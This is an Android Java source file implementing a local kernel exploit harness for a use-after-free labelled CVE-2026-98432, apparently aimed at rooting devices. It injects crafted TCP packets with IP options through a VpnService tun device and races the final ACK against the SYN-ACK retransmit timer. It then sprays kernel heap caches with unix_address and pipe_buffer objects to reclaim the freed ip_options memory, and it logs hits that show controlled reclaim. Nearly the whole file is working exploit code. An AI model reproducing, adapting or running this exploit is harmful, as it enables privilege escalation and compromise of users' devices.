package com.littlecodesauce.oplusroot;

import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.net.LocalSocket;
import android.net.LocalSocketAddress;
import android.net.VpnService;
import android.os.ParcelFileDescriptor;
import android.system.Os;
import android.util.Log;

import java.io.File;
import java.io.FileDescriptor;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.net.InetSocketAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.lang.reflect.Method;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.Random;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.atomic.AtomicLong;

/**
 * CVE-2026-98432 local race harness (VpnService tun injector).
 *
 * Threads:
 *   syn workers  : inject SYN(+40B IP options) with a cold source, arming the
 *                  SYN-ACK retransmit timer on their CPU;
 *   ack workers  : fire the final ACK near the timer tick, from other CPUs;
 *   reader       : read SYN-ACKs from tun, record seq and option length;
 *   janitor      : fire due ACKs, spray 28B-option request sockets, detect
 *                  stalls (recreate the listener socket) and log stats.
 *
 * The only control channels are a local file cve_cfg.txt (hot reload) and
 * explicit broadcasts used by Termux (start/stop/restart).  No network I/O.
 */
public class Cve98432VpnService extends VpnService implements Runnable {
    static final String TAG = "CVELab";
    static final String IP = "10.7.7.1";
    static final int PORT = 47777;
    static final String ACTION_START = "com.cve.lab.START";

    // ---- tunables (hot reload from <external files dir>/cve_cfg.txt) ----
    static volatile int cfgSynWorkers = 2;
    static volatile int cfgAckWorkers = 6;
    static volatile int cfgInflight = 64;
    static volatile int cfgSynGapMs = 5;
    static volatile long cfgDelayNs = 1000000000L;
    static volatile long cfgSkewStartNs = -20000000L;
    static volatile long cfgSkewStepNs = 2000000L;
    static volatile int cfgSkewCount = 31;
    static volatile int cfgOptLen = 40;
    static volatile int cfgSpray = 8;
    static volatile int cfgSprayOptLen = 28;
    static volatile int cfgRunSec = 120;
    static volatile int cfgStallSec = 8;
    static volatile int cfgListenerResetSec = 20;

    // spray_mode: 0 = none, 1 = SYN/IP_OPTIONS spray, 2 = AF_UNIX abstract-name
    // spray (unix_address objects), 3 = both.
    static volatile int cfgSprayMode = 3;
    static volatile int cfgUnixThreads = 1;
    static volatile int cfgUnixNameLen = 100;   // 81 -> unix_address 12+84 = 96 (kmalloc-96)
                                               // 107 -> 12+110 = 122 (kmalloc-128)
    static volatile int cfgUnixOptByte = 24;   // byte placed at ip_options.optlen offset
    static volatile int cfgUnixKeep = 512;
    static volatile int cfgUnixInline = 0;
    static volatile int cfgUnixResetInline = 0;
    static volatile int cfgUnixAckInline = 8;
    static volatile int cfgPipeThreads = 0;
    static volatile int cfgPipeKeep = 48;
    static volatile int cfgPipeSize = 12288;

    static volatile String status = "idle";
    static volatile String logPath = "";
    static volatile boolean running = false;
    static volatile Cve98432VpnService current = null;

    static final AtomicLong synSent = new AtomicLong();
    static final AtomicLong synacks = new AtomicLong();
    static final AtomicLong acks = new AtomicLong();
    static final AtomicLong hits = new AtomicLong();
    static final AtomicLong cleared = new AtomicLong();
    static final AtomicLong attempts = new AtomicLong();
    static final AtomicLong listenerResets = new AtomicLong();
    static final AtomicLong errors = new AtomicLong();
    static final AtomicLong unixTries = new AtomicLong();
    static final AtomicLong unixFails = new AtomicLong();
    static final AtomicLong pipeTries = new AtomicLong();
    static final AtomicLong pipeFails = new AtomicLong();
    static volatile long lastSynackMs = 0;

    private ParcelFileDescriptor pfd;
    private FileOutputStream out;
    private FileInputStream in;
    private final Object writeLock = new Object();
    private volatile ServerSocket listener;
    private final ConcurrentHashMap<Integer, Pending> pending = new ConcurrentHashMap<>();
    private final Random rnd = new Random();
    private File logFile;
    private volatile long cfgMtime = 0;
    private final SimpleDateFormat ts = new SimpleDateFormat("HH:mm:ss.SSS", Locale.US);

    static class Pending {
        int sport;
        int isn;
        int peer;
        int optLen;
        volatile int serverSeq;
        long t0;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        String cmd = (intent == null) ? null : intent.getStringExtra("cmd");
        if (running) {
            if ("restart".equals(cmd)) {
                log("in-place restart requested");
                stopHarness();
                sleep(250);
                startHarness();
            } else if ("stopself".equals(cmd)) {
                log("stop self requested");
                stopHarness();
                stopSelf();
            }
            return START_NOT_STICKY;
        }
        if ("stopself".equals(cmd) || "restart".equals(cmd)) {
            // service was not running; a restart becomes a normal start
        }
        return startHarness();
    }

    private int startHarness() {
        try {
            Builder b = new Builder();
            b.setSession("cvelab");
            b.addAddress(IP, 32);
            b.addRoute("172.16.0.0", 12);
            pfd = b.establish();
            if (pfd == null) {
                status = "establish returned null";
                return START_NOT_STICKY;
            }
            // Use the tun fd directly for both directions: duplicating it via
            // ParcelFileDescriptor.dup() without keeping a strong reference is
            // unsafe (a GC-finalized dup can close the fd under us).
            out = new FileOutputStream(pfd.getFileDescriptor());
            in = new FileInputStream(pfd.getFileDescriptor());
            File dir = getFilesDir();
            if (dir == null) dir = getFilesDir();
            if (!dir.exists()) dir.mkdirs();
            logFile = new File(dir, "cve98432.log");
            logPath = logFile.getAbsolutePath();
            log("run start tun=" + IP + "/32 route=172.16.0.0/12 log=" + logPath);
            readConfig();
            logCfg();
            startForegroundCompat();
            running = true;
            current = this;
            new Thread(new Runnable() {
                public void run() {
                    sleep(cfgRunSec * 1000L);
                    running = false;
                    stopSelf();
                }
            }, "cve98432-watchdog").start();
            lastSynackMs = System.currentTimeMillis();
            new Thread(this, "driver").start();
        } catch (Throwable t) {
            status = "start failed: " + t;
            log("start failed " + t);
        }
        return START_NOT_STICKY;
    }

    @Override
    public void onDestroy() {
        stopHarness();
        super.onDestroy();
    }

    private void stopHarness() {
        running = false;
        current = null;
        try { ServerSocket s = listener; listener = null; if (s != null) s.close(); } catch (Throwable ignored) {}
        pending.clear();
        try { if (out != null) out.close(); } catch (Throwable ignored) {}
        try { if (in != null) in.close(); } catch (Throwable ignored) {}
        try { if (pfd != null) pfd.close(); } catch (Throwable ignored) {}
        out = null; in = null; pfd = null;
        log("run stop");
    }

    @Override
    public void run() {
        startListener();
        Thread reader = new Thread(new Runnable() { public void run() { readerLoop(); } }, "reader");
        reader.start();
        for (int i = 0; i < cfgSynWorkers; i++) {
            Thread t = new Thread(new Runnable() { public void run() { synLoop(); } }, "syn" + i);
            t.start();
        }
        for (int i = 0; i < cfgAckWorkers; i++) {
            Thread t = new Thread(new Runnable() { public void run() { ackLoop(); } }, "ack" + i);
            t.start();
        }
        for (int i = 0; i < Math.max(0, cfgUnixThreads); i++) {
            final int idx = i;
            Thread t = new Thread(new Runnable() { public void run() { unixLoop(idx); } }, "unix" + i);
            t.start();
        }
        for (int i = 0; i < Math.max(0, cfgPipeThreads); i++) {
            final int idx = i;
            Thread t = new Thread(new Runnable() { public void run() { pipeSprayLoop(idx); } }, "pipe" + i);
            t.start();
        }
        janitorLoop();
        stopSelf();
    }

    private static final java.util.concurrent.atomic.AtomicLong inlineSeq =
            new java.util.concurrent.atomic.AtomicLong();

    /**
     * Synchronised with the ACK/free window: bind+close unix sockets on this
     * CPU right after the ACK, so a freshly freed ip_options_rcu slot is
     * reclaimed by a unix_address object at the right moment.
     */
    private void inlineUnixSpray(int n) {
        for (int i = 0; i < n; i++) {
            unixTries.incrementAndGet();
            try {
                String nm = unixName(0x5555, inlineSeq.getAndIncrement(), cfgUnixNameLen, cfgUnixOptByte);
                LocalSocket s = new LocalSocket();
                s.bind(new LocalSocketAddress(nm, LocalSocketAddress.Namespace.ABSTRACT));
                s.close();
            } catch (Throwable t) {
                long f = unixFails.incrementAndGet();
                if (f == 1 || (f % 10000) == 0) log("inline unix bind fail " + f + " " + t);
            }
        }
    }

    private static Integer fcntlInt(FileDescriptor fd, int cmd, int arg) {
        String[] classes = {"libcore.io.Linux", "android.system.Os"};
        for (String cn : classes) {
            try {
                Class<?> c = Class.forName(cn);
                for (Method m : c.getDeclaredMethods()) {
                    if (!m.getName().equals("fcntlInt")) continue;
                    Class<?>[] pt = m.getParameterTypes();
                    if (pt.length != 3 || pt[0] != FileDescriptor.class
                            || pt[1] != int.class || pt[2] != int.class) continue;
                    m.setAccessible(true);
                    Object r = m.invoke(null, fd, cmd, arg);
                    if (r instanceof Integer) return (Integer) r;
                    return 0;
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    /**
     * Pipe-ring spray: F_SETPIPE_SZ to 3 pages gives a 3*40 = 120 byte
     * struct pipe_buffer array in kmalloc-128.  Anonymous pipe buffers are
     * written with flags=0, so a UAF read against this object shows up as
     * SYNACK option length 0 (CLEARED) -- proof of controlled reclaim.
     */
    private void pipeSprayLoop(int id) {
        java.util.ArrayList<ParcelFileDescriptor> keep =
                new java.util.ArrayList<ParcelFileDescriptor>();
        boolean warned = false;
        while (running) {
            if ((cfgSprayMode & 4) == 0) { sleep(20); continue; }
            pipeTries.incrementAndGet();
            ParcelFileDescriptor r = null, w = null;
            try {
                ParcelFileDescriptor[] p = ParcelFileDescriptor.createPipe();
                r = p[0]; w = p[1];
                int want = cfgPipeSize;
                Integer fr = fcntlInt(w.getFileDescriptor(), 1031 /*F_SETPIPE_SZ*/, want);
                if (!warned) {
                    warned = true;
                    log("pipe F_SETPIPE_SZ want=" + want + " ret=" + fr);
                }
                if (fr != null && fr <= 0) pipeFails.incrementAndGet();
                byte[] buf = new byte[want];
                java.util.Arrays.fill(buf, (byte) 0x41);
                int off = 0;
                while (off < buf.length) {
                    int n = Os.write(w.getFileDescriptor(), buf, off, buf.length - off);
                    if (n <= 0) break;
                    off += n;
                }
                keep.add(r); keep.add(w);
                r = null; w = null;
                if (keep.size() > cfgPipeKeep * 2) {
                    for (int k = 0; k < 2; k++) {
                        ParcelFileDescriptor o = keep.remove(0);
                        try { o.close(); } catch (Throwable ignored) {}
                    }
                }
            } catch (Throwable t) {
                pipeFails.incrementAndGet();
                if (!warned) { warned = true; log("pipe spray err " + t); }
                sleep(2);
            } finally {
                if (r != null) { try { r.close(); } catch (Throwable ignored) {} }
                if (w != null) { try { w.close(); } catch (Throwable ignored) {} }
            }
        }
        for (ParcelFileDescriptor o : keep) {
            try { o.close(); } catch (Throwable ignored) {}
        }
    }

    /** AF_UNIX abstract bind spray: kmalloc-96/128 `struct unix_address`. */
    private void unixLoop(int id) {
        java.util.ArrayList<LocalSocket> keep = new java.util.ArrayList<LocalSocket>();
        long seq = 0;
        String name = null;
        String lastErr = null;
        while (running) {
            try {
                if ((cfgSprayMode & 2) == 0) { sleep(20); continue; }
                name = unixName(id, seq++, cfgUnixNameLen, cfgUnixOptByte);
                LocalSocket s = new LocalSocket();
                s.bind(new LocalSocketAddress(name, LocalSocketAddress.Namespace.ABSTRACT));
                keep.add(s);
                if (keep.size() > cfgUnixKeep) {
                    LocalSocket o = keep.remove(0);
                    try { o.close(); } catch (Throwable ignored) {}
                }
            } catch (Throwable t) {
                String m = String.valueOf(t);
                if (!m.equals(lastErr)) {
                    lastErr = m;
                    log("unix bind err " + m);
                }
                sleep(1);
            }
        }
        for (LocalSocket s : keep) {
            try { s.close(); } catch (Throwable ignored) {}
        }
    }

    private static String unixName(int id, long seq, int len, int optByte) {
        char[] c = new char[len];
        long v = (id * 0x9E3779B1L) ^ (seq * 0x85EBCA77L) ^ (System.nanoTime() & 0xffff);
        for (int i = 0; i < 9 && i < len; i++) {
            c[i] = (char) (0x21 + (int) ((v >>> (i * 3)) & 0x3f)); // 1-byte UTF-8
        }
        if (len > 9) c[9] = (char) (optByte & 0xff);
        // Keep every byte non-zero: some Java socket layers truncate an
        // abstract name at the first NUL, which would put the object in the
        // wrong kmalloc cache.  0x04 sets ip_options.is_changed only.
        for (int i = 10; i < 17 && i < len; i++) c[i] = 0x04;
        for (int i = 17; i < 57 && i < len; i++) c[i] = (char) ('A' + ((i - 17) % 26));
        for (int i = 57; i < len; i++) c[i] = 'q';
        return new String(c);
    }

    private void startListener() {
        try {
            ServerSocket ss = new ServerSocket();
            ss.setReuseAddress(true);
            ss.bind(new InetSocketAddress(PORT), 64);
            listener = ss;
            Thread t = new Thread(new Runnable() {
                public void run() {
                    final ServerSocket ls = listener;
                    try {
                        while (running && ls == listener) {
                            Socket s = ls.accept();
                            try { s.close(); } catch (Throwable ignored) {}
                            // The child socket is destroyed by close() on this CPU,
                            // freeing inet_opt here: reclaim it immediately.
                            if ((cfgSprayMode & 2) != 0 && cfgUnixInline > 0) {
                                inlineUnixSpray(cfgUnixInline);
                            }
                        }
                    } catch (Throwable ignored) {
                    }
                }
            }, "listener");
            t.start();
            log("listener up");
        } catch (Throwable t) {
            log("listener start failed " + t);
        }
    }

    private void resetListener() {
        try {
            ServerSocket old = listener;
            listener = null;
            if (old != null) old.close();
        } catch (Throwable ignored) {}
        pending.clear();
        // Closing the listening socket destroys all pending request socks on
        // this CPU; their ip_options_rcu objects are freed here.  Reclaim the
        // slots with controlled unix_address objects immediately.
        if ((cfgSprayMode & 2) != 0 && cfgUnixResetInline > 0) {
            inlineUnixSpray(cfgUnixResetInline);
        }
        sleep(100);
        startListener();
        listenerResets.incrementAndGet();
        lastSynackMs = System.currentTimeMillis();
        log("listener reset n=" + listenerResets.get());
    }

    private void synLoop() {
        while (running) {
            try {
                if (pending.size() >= cfgInflight) { sleep(2); continue; }
                int round = (int) attempts.getAndIncrement();
                int peer = coldAddr(round * 7 + rnd.nextInt(13));
                int sport = 20000 + rnd.nextInt(40000);
                int isn = rnd.nextInt();
                int synOptLen = cfgOptLen;
                Pending p = new Pending();
                p.sport = sport; p.isn = isn; p.peer = peer; p.optLen = synOptLen;
                p.t0 = System.nanoTime();
                byte[] opts = rrOpts(synOptLen, 0x52410000 | (round & 0xffff));
                pending.put(sport, p);
                writeTun(buildTcp(intToStr(peer), IP, sport, PORT, isn, 0, 0x02, opts));
                synSent.incrementAndGet();
                sleep(cfgSynGapMs);
            } catch (Throwable t) {
                errors.incrementAndGet();
                sleep(20);
            }
        }
    }

    private void ackLoop() {
        while (running) {
            try {
                maybeFireAcks();
                Thread.sleep(0, 200000);
            } catch (Throwable t) {
                sleep(5);
            }
        }
    }

    private void janitorLoop() {
        long lastListenerReset = System.currentTimeMillis();
        long lastStats = System.currentTimeMillis();
        while (running) {
            try {
                maybeReloadConfig();
                maybeFireAcks();
                long now = System.currentTimeMillis();
                if (now - lastSynackMs > cfgStallSec * 1000L) {
                    resetListener();
                    lastListenerReset = now;
                } else if (now - lastListenerReset > cfgListenerResetSec * 1000L) {
                    resetListener();
                    lastListenerReset = now;
                }
                long now2 = System.nanoTime();
                for (Pending p : pending.values()) {
                    if (p != null && p.serverSeq == 0 && now2 - p.t0 > 3000000000L) {
                        pending.remove(p.sport);
                    }
                }
                if (now - lastStats > 5000) {
                    lastStats = now;
                    log("stats tries=" + attempts.get() + " syn=" + synSent.get()
                            + " synack=" + synacks.get() + " ack=" + acks.get()
                            + " hits=" + hits.get() + " cleared=" + cleared.get()
                            + " inflight=" + pending.size() + " resets=" + listenerResets.get()
                            + " err=" + errors.get() + " unix=" + unixTries.get() + "/" + unixFails.get()
                            + " pipe=" + pipeTries.get() + "/" + pipeFails.get());
                }
                sleep(20);
            } catch (Throwable t) {
                errors.incrementAndGet();
                sleep(50);
            }
        }
    }

    private void maybeFireAcks() {
        if (pending.isEmpty()) return;
        long now = System.nanoTime();
        for (Pending p : pending.values()) {
            if (p == null || p.serverSeq == 0) continue;
            int attempt = p.sport & 0x3ff;
            long skew = cfgSkewStartNs + (long)(attempt % cfgSkewCount) * cfgSkewStepNs;
            long fire = p.t0 + cfgDelayNs + skew;
            if (now < fire) continue;
            if (pending.remove(p.sport) == null) continue;
            byte[] opts = rrOpts(cfgOptLen, 0x52410000 | (p.sport & 0xffff));
            writeTun(buildTcp(intToStr(p.peer), IP, p.sport, PORT, p.isn + 1, p.serverSeq + 1, 0x10, opts));
            acks.incrementAndGet();
            // Reclaim first (closest to the free), then run the SYN spray.
            if ((cfgSprayMode & 2) != 0 && cfgUnixAckInline > 0) {
                inlineUnixSpray(cfgUnixAckInline);
            }
            for (int k = 0; ((cfgSprayMode & 1) != 0) && k < cfgSpray; k++) {
                int ss = 20000 + rnd.nextInt(40000);
                int speer = coldAddr(0x777 + k * 31 + (int)(acks.get() & 0xff));
                writeTun(buildTcp(intToStr(speer), IP, ss, PORT, rnd.nextInt(), 0, 0x02,
                        rrOpts(cfgSprayOptLen, 0x52430000 | (k & 0xffff))));
            }
        }
    }

    private void readerLoop() {
        byte[] buf = new byte[2048];
        int local = toInt(IP);
        while (running) {
            int n;
            try {
                n = in.read(buf);
            } catch (Throwable t) {
                log("reader stopped " + t);
                return;
            }
            if (n < 40) continue;
            int ihl = (buf[0] & 0x0f) * 4;
            if (ihl < 20 || n < ihl + 20) continue;
            if ((buf[9] & 0xff) != 6) continue;
            if (read32(buf, 12) != local) continue;
            int sp = read16(buf, ihl);
            int dp = read16(buf, ihl + 2);
            if (sp != PORT) continue;
            int flags = buf[ihl + 13] & 0xff;
            if ((flags & 0x12) != 0x12) continue;
            int optlen = ihl - 20;
            int seq = read32(buf, ihl + 4);
            lastSynackMs = System.currentTimeMillis();
            Pending p = pending.get(dp);
            if (p != null) {
                int expect = p.optLen;
                if (p.serverSeq == 0) p.serverSeq = seq;
                if (optlen == 0) {
                    cleared.incrementAndGet();
                    log("CLEARED sport=" + dp + " expect=" + expect);
                } else if (optlen != expect) {
                    hits.incrementAndGet();
                    log("HIT sport=" + dp + " expect=" + expect + " got=" + optlen
                            + " raw=" + hex(buf, 20, Math.min(optlen, 96)));
                }
            }
            synacks.incrementAndGet();
        }
    }

    private void writeTun(byte[] pkt) {
        if (pkt == null) return;
        try {
            synchronized (writeLock) {
                out.write(pkt);
            }
        } catch (Throwable t) {
            long e = errors.incrementAndGet();
            if (e == 1 || (e % 1000) == 0) log("write error " + e + " " + t);
        }
    }

    // ---------------- control / config ----------------



    private void startForegroundCompat() {
        try {
            String ch = "cvelab";
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm.getNotificationChannel(ch) == null) {
                nm.createNotificationChannel(new NotificationChannel(ch, "CVELab", NotificationManager.IMPORTANCE_LOW));
            }
            PendingIntent pi = PendingIntent.getActivity(this, 0, new Intent(this, MainActivity.class), PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            Notification n = new Notification.Builder(this, ch)
                    .setContentTitle("CVELab race harness")
                    .setContentText("running")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setContentIntent(pi)
                    .setOngoing(true)
                    .build();
            startForeground(0x1234, n);
        } catch (Throwable t) {
            log("startForeground failed " + t);
        }
    }

    private void maybeReloadConfig() {
        try {
            File dir = getFilesDir();
            if (dir == null) return;
            File f = new File(dir, "cve_cfg.txt");
            long m = f.exists() ? f.lastModified() : 0;
            if (m != cfgMtime) {
                cfgMtime = m;
                readConfig();
                logCfg();
            }
        } catch (Throwable ignored) {}
    }

    private void readConfig() {
        try {
            File dir = getFilesDir();
            if (dir == null) return;
            File f = new File(dir, "cve_cfg.txt");
            if (!f.exists()) { log("no cfg file"); return; }
            java.io.BufferedReader br = new java.io.BufferedReader(
                    new java.io.InputStreamReader(new java.io.FileInputStream(f), "UTF-8"));
            String line;
            while ((line = br.readLine()) != null) {
                line = line.trim();
                if (line.length() == 0 || line.startsWith("#") || !line.contains("=")) continue;
                String k = line.substring(0, line.indexOf('=')).trim();
                String v = line.substring(line.indexOf('=') + 1).trim();
                try {
                    if (k.equals("syn_workers")) cfgSynWorkers = Math.max(1, Integer.parseInt(v));
                    else if (k.equals("ack_workers")) cfgAckWorkers = Math.max(1, Integer.parseInt(v));
                    else if (k.equals("inflight")) cfgInflight = Math.max(1, Integer.parseInt(v));
                    else if (k.equals("syn_gap_ms")) cfgSynGapMs = Math.max(0, Integer.parseInt(v));
                    else if (k.equals("delay_ns")) cfgDelayNs = Long.parseLong(v);
                    else if (k.equals("skew_start_ns")) cfgSkewStartNs = Long.parseLong(v);
                    else if (k.equals("skew_step_ns")) cfgSkewStepNs = Long.parseLong(v);
                    else if (k.equals("skew_count")) cfgSkewCount = Math.max(1, Integer.parseInt(v));
                    else if (k.equals("opt_len")) cfgOptLen = Integer.parseInt(v);
                    else if (k.equals("spray")) cfgSpray = Math.max(0, Integer.parseInt(v));
                    else if (k.equals("spray_opt_len")) cfgSprayOptLen = Integer.parseInt(v);
                    else if (k.equals("run_sec")) cfgRunSec = Math.max(10, Integer.parseInt(v));
                    else if (k.equals("stall_sec")) cfgStallSec = Math.max(2, Integer.parseInt(v));
                    else if (k.equals("listener_reset_sec")) cfgListenerResetSec = Math.max(5, Integer.parseInt(v));
                    else if (k.equals("spray_mode")) cfgSprayMode = Integer.parseInt(v);
                    else if (k.equals("unix_threads")) cfgUnixThreads = Math.max(1, Integer.parseInt(v));
                    else if (k.equals("unix_name_len")) cfgUnixNameLen = Integer.parseInt(v);
                    else if (k.equals("unix_opt_byte")) cfgUnixOptByte = Integer.parseInt(v);
                    else if (k.equals("unix_keep")) cfgUnixKeep = Math.max(0, Integer.parseInt(v));
                    else if (k.equals("unix_inline")) cfgUnixInline = Math.max(0, Integer.parseInt(v));
                    else if (k.equals("unix_reset_inline")) cfgUnixResetInline = Math.max(0, Integer.parseInt(v));
                    else if (k.equals("unix_ack_inline")) cfgUnixAckInline = Math.max(0, Integer.parseInt(v));
                    else if (k.equals("pipe_threads")) cfgPipeThreads = Math.max(0, Integer.parseInt(v));
                    else if (k.equals("pipe_keep")) cfgPipeKeep = Math.max(0, Integer.parseInt(v));
                    else if (k.equals("pipe_size")) cfgPipeSize = Math.max(4096, Integer.parseInt(v));
                } catch (Throwable ignored) {}
            }
            br.close();
        } catch (Throwable t) {
            log("readConfig failed " + t);
        }
    }

    private void logCfg() {
        log("cfg syn=" + cfgSynWorkers + " ack=" + cfgAckWorkers + " inflight=" + cfgInflight
                + " gap=" + cfgSynGapMs + " delay_ms=" + (cfgDelayNs / 1000000L)
                + " skew_us=" + (cfgSkewStartNs / 1000L) + ".."
                + ((cfgSkewStartNs + (cfgSkewCount - 1) * cfgSkewStepNs) / 1000L)
                + " opt=" + cfgOptLen + " spray=" + cfgSpray + "/" + cfgSprayOptLen
                + " run_s=" + cfgRunSec + " stall_s=" + cfgStallSec + " lreset_s=" + cfgListenerResetSec
                + " smode=" + cfgSprayMode + " unix=" + cfgUnixThreads + "/" + cfgUnixNameLen + "/" + cfgUnixOptByte
                + " inline=" + cfgUnixInline + " reset_inline=" + cfgUnixResetInline
                + " ack_inline=" + cfgUnixAckInline
                + " pipe=" + cfgPipeThreads + "/" + cfgPipeKeep + "/" + cfgPipeSize);
    }

    public static boolean isRunning() {
        return running;
    }

    public static long hitCount() {
        return hits.get();
    }

    public static int runSeconds() {
        return cfgRunSec;
    }

    public static String statusText() {
        return "status=" + status + " running=" + running + "\n"
                + "tries=" + attempts.get() + " syn=" + synSent.get() + " synack=" + synacks.get()
                + " ack=" + acks.get() + " hits=" + hits.get() + " cleared=" + cleared.get()
                + " resets=" + listenerResets.get() + " err=" + errors.get() + "\n"
                + "log=" + logPath;
    }

    static void logLine(Context c, String s) {
        try {
            File dir = c.getFilesDir();
            if (dir == null) return;
            File f = new File(dir, "cve98432.log");
            FileOutputStream fos = new FileOutputStream(f, true);
            String t = new SimpleDateFormat("HH:mm:ss.SSS", Locale.US).format(new Date());
            fos.write((t + " [receiver] " + s + "\n").getBytes("UTF-8"));
            fos.close();
        } catch (Throwable ignored) {}
    }

    private void log(String s) {
        Log.i(TAG, s);
        if (logFile == null) return;
        try {
            synchronized (this) {
                FileOutputStream fos = new FileOutputStream(logFile, true);
                fos.write((ts.format(new Date()) + " " + s + "\n").getBytes("UTF-8"));
                fos.close();
            }
        } catch (Throwable ignored) {}
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }

    // ---------------- packet construction ----------------

    static byte[] rrOpts(int total, int tag) {
        byte[] o = new byte[total];
        o[0] = 7;
        o[1] = (byte) (total == 40 ? 39 : total - 1);
        o[2] = 4;
        o[3] = (byte) ((tag >> 24) & 0xff);
        o[4] = (byte) ((tag >> 16) & 0xff);
        o[5] = (byte) ((tag >> 8) & 0xff);
        o[6] = (byte) (tag & 0xff);
        o[total - 1] = 1;
        return o;
    }

    static byte[] buildTcp(String srcS, String dstS, int sport, int dport, int seq, int ack, int flags, byte[] opts) {
        int olen = (opts == null) ? 0 : opts.length;
        int ihl = 20 + olen;
        byte[] p = new byte[ihl + 20];
        int src = toInt(srcS);
        int dst = toInt(dstS);
        p[0] = (byte) (0x40 | (ihl / 4));
        put16(p, 2, p.length);
        put16(p, 4, (int) ((System.nanoTime() >>> 16) & 0xffff));
        put16(p, 6, 0x4000);
        p[8] = 64;
        p[9] = 6;
        put32(p, 12, src);
        put32(p, 16, dst);
        if (olen > 0) System.arraycopy(opts, 0, p, 20, olen);
        put16(p, 10, csum(p, 0, ihl, 0));
        int t = ihl;
        put16(p, t, sport);
        put16(p, t + 2, dport);
        put32(p, t + 4, seq);
        put32(p, t + 8, ack);
        p[t + 12] = (byte) 0x50;
        p[t + 13] = (byte) flags;
        put16(p, t + 14, 0xffff);
        put16(p, t + 16, 0);
        put16(p, t + 18, 0);
        int sum = ((src >> 16) & 0xffff) + (src & 0xffff) + ((dst >> 16) & 0xffff) + (dst & 0xffff) + 6 + 20;
        put16(p, t + 16, csum(p, t, 20, sum));
        return p;
    }

    static int csum(byte[] b, int off, int len, int init) {
        long s = init & 0xffffffffL;
        for (int i = 0; i < len; i += 2) {
            int hi = b[off + i] & 0xff;
            int lo = (i + 1 < len) ? (b[off + i + 1] & 0xff) : 0;
            s += (hi << 8) | lo;
        }
        while ((s >> 16) != 0) s = (s & 0xffff) + (s >> 16);
        return (int) (~s) & 0xffff;
    }

    static int coldAddr(int n) {
        n &= 0xfffff;
        int a = 16 + ((n >> 8) & 0x0f);
        int b = n & 0xff;
        int c = 1 + ((n >> 12) & 0xfe);
        return ((172 & 0xff) << 24) | ((a & 0xff) << 16) | ((b & 0xff) << 8) | (c & 0xff);
    }

    static int toInt(String s) {
        String[] a = s.split("\\.");
        return ((Integer.parseInt(a[0]) & 0xff) << 24) | ((Integer.parseInt(a[1]) & 0xff) << 16)
                | ((Integer.parseInt(a[2]) & 0xff) << 8) | (Integer.parseInt(a[3]) & 0xff);
    }

    static String intToStr(int v) {
        return ((v >>> 24) & 0xff) + "." + ((v >>> 16) & 0xff) + "." + ((v >>> 8) & 0xff) + "." + (v & 0xff);
    }

    static int read16(byte[] b, int o) { return ((b[o] & 0xff) << 8) | (b[o + 1] & 0xff); }
    static int read32(byte[] b, int o) {
        return ((b[o] & 0xff) << 24) | ((b[o + 1] & 0xff) << 16) | ((b[o + 2] & 0xff) << 8) | (b[o + 3] & 0xff);
    }
    static void put16(byte[] b, int o, int v) { b[o] = (byte) ((v >> 8) & 0xff); b[o + 1] = (byte) (v & 0xff); }
    static void put32(byte[] b, int o, int v) {
        b[o] = (byte) ((v >> 24) & 0xff); b[o + 1] = (byte) ((v >> 16) & 0xff);
        b[o + 2] = (byte) ((v >> 8) & 0xff); b[o + 3] = (byte) (v & 0xff);
    }
    static String hex(byte[] b, int off, int len) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < len && off + i < b.length; i++) sb.append(String.format("%02x", b[off + i] & 0xff));
        return sb.toString();
    }
}
